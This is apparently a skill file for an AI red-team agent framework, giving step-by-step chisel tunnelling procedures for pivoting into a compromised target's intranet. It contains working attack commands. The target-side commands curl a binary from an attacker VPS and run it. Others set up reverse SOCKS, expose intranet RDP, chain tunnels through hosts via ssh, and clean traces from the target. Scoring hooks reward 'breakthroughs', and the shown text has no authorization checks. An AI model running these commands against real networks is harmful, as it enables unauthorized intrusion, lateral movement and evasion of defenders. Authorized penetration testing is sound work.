---
name: chisel-tunnel
description: chisel tunnel: a multiplexed tunnel wrapped in HTTP/WebSocket, the easiest way through egress restrictions and reverse proxies
whenToUse: When suo5 does not apply (non-WebShell entry), the target can only egress over HTTP, or port forwarding / a stable SOCKS is needed
role: internal
enabled: true
---

# chisel (HTTP tunnel / port forwarding)

> **Load the VPS config first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from local configuration,
> first written into `$DSH_HOME/.env` by `bash $DSH_HOME/redteam/setup.sh`. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it has never been configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

`chisel` wraps TCP traffic inside **HTTP/WebSocket**, so it is **the easiest to push through egress policies and reverse proxies that only allow 80/443**.
Its division of labor with suo5:

| | suo5 | chisel |
| --- | --- | --- |
| Entry prerequisite | **A WebShell is required** (HTTP channel) | **Only command execution is required** (able to run a binary) |
| Transport | HTTP long connection (disguised as normal requests) | HTTP/WebSocket (upgrade) |
| Strength | Entering the intranet from a web entry point, reusable by the user | Entering the intranet from a shell/RCE entry point; flexible port forwarding |
| Noise | Low (looks like ordinary web requests) | Low-to-medium (the WebSocket signature is a bit more visible) |

**Selection rule**: with a WebShell → prefer `suo5-tunnel`; with only command execution/RCE, or when precise port forwarding is needed → use chisel.

## Local binaries

| File | Path |
| --- | --- |
| chisel (Linux amd64; server and client are the same binary) | `$DSH_HOME/redteam/toolkit/chisel/chisel` (v1.12.0) |

Already synced to the VPS payload directory: `http://$REDTEAM_VPS_HOST:9100/` (the target can `curl` it directly).

## 1. Reverse SOCKS (most common: the target connects out to us)

```bash
# 1) Start the server on our VPS (run it inside tmux; do not let an SSH disconnect kill it)
tmux new -s chisel
$DSH_HOME/redteam/toolkit/chisel/chisel server -p 9443 --reverse --socks5
#    --reverse  let clients register reverse tunnels
#    --socks5   enable the built-in SOCKS5 (usable on that port once a client connects)
#    optional hardening: --auth user:pass   add authentication so it cannot be found and used for free
#    optional disguise: --backend http://127.0.0.1:80  forward web traffic to a local site

# 2) Start the client on the target side (run it through an existing RCE/command-execution point; pull the binary up first)
curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c
/tmp/c client $REDTEAM_VPS_HOST:9443 R:socks
#    R:socks = reverse SOCKS; once connected, port 1080 on the VPS is the intranet SOCKS5 entry point

# 3) Reach the intranet from this machine through the VPS's SOCKS
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
#    runs/proxychains-1080.conf contains: socks5 $REDTEAM_VPS_HOST 1080
#    ⛔ Do not modify the system /etc/proxychains4.conf; use -f to point at a temporary config under runs/
```

## 2. Reverse port forwarding (expose an intranet port)

```bash
# Target side: map intranet 10.0.0.5:3389 to port 13389 on the VPS
/tmp/c client $REDTEAM_VPS_HOST:9443 R:13389:10.0.0.5:3389
# This machine: connecting directly to VPS:13389 is intranet 3389
rdesktop $REDTEAM_VPS_HOST:13389
```

## 3. Forward SOCKS (the target can reach us directly, but we want to actively connect into the target's intranet)

```bash
# Start the server on the target side
/tmp/c server -p 9443 --socks5
# Our side starts a client doing local forwarding
chisel client <target>:9443 1080:socks
# Then point proxychains at 127.0.0.1:1080
```

## 4. Multi-hop / chaining

```bash
# Tunnel A already exists (suo5 → 127.0.0.1:1080); through A, start another chisel on intranet host B
proxychains4 -f runs/proxychains-1080.conf \
  ssh user@10.0.0.6 "curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c && nohup /tmp/c client $REDTEAM_VPS_HOST:9443 R:socks2 &"
# Expand the reachable range layer by layer; register the tunnel and reachable segments at each layer
```

## 5. Discipline and self-preservation

1. **It must run inside tmux / nohup**: the tunnel dies when the session drops (`nohup ... &` or `tmux`).
2. **Add authentication to the server**: a chisel server on a public VPS will be port-scanned; add `--auth user:pass` and shut it down with `pkill` when done.
3. **Port choice**: do not use 80/443 (they may be taken by other services on the VPS); use high ports such as 9443/8443;
   **the VPS security group must allow them**.
4. **Clean up traces and files on the target side**: `/tmp/c` can be deleted after use; be careful not to place the binary on an obviously distinctive path.
5. **Do not pass off a proxy on your own VPS as a "breakthrough"**: the tunnel registration's `entry_kind` must clearly state the target-side end (see below).

## 6. Output and persistence (mandatory)

1. **Tunnel registration `redteam_tunnel_add`**, with every field filled in:
   - `kind`: `chisel`;
   - `listen`: **the listen address the user can actually use** (e.g. `$REDTEAM_VPS_HOST:1080` or `127.0.0.1:1080`);
   - `entry`: the target-side entry (e.g. `/tmp/c client on 10.0.0.6 → VPS:9443`);
   - `reach`: **reachable segments** (e.g. `10.0.0.0/24`; fill it in after actually testing, do not guess);
   - `entry_kind`: **must be `target-outbound`** (target callback, or a chisel client running on the target) or
     `target-http` (through the target WebShell), `target-agent` (through a process already controlled on the target);
     ⛔ Opening a proxy only on your own VPS is `self-only` — **that gets flagged as "not a breakthrough"**;
   - `command`: the full command text (both the server and client halves).
2. **Actually test connectivity**: `curl --socks5-hostname <listen> http://<intranet target>/` or `proxychains4 -f ... curl ...`;
   the tunnel only counts as established once it works; then write the status back with `redteam_session_check`.
3. **Scoring**: tunnel reaches the intranet → `redteam_score_hit` (`boundary`, with evidence as "隧道地址｜可达网段｜实测访问到的内网目标" = "tunnel address | reachable segments | intranet targets actually reached");
   lateral movement to other hosts through it → `server-host`.
4. **Deliver to the user**: provide a directly pasteable configuration — `socks5://<listen>` (or `ssh -D` / an frp mapping to the user's machine),
   stating the listen address and port clearly, and noting that this tunnel crossed the target's boundary.
5. `redteam_chain_add` for each key action (`stage_code=boundary-logical`), with `tool` holding the command text and `result` the output summary.
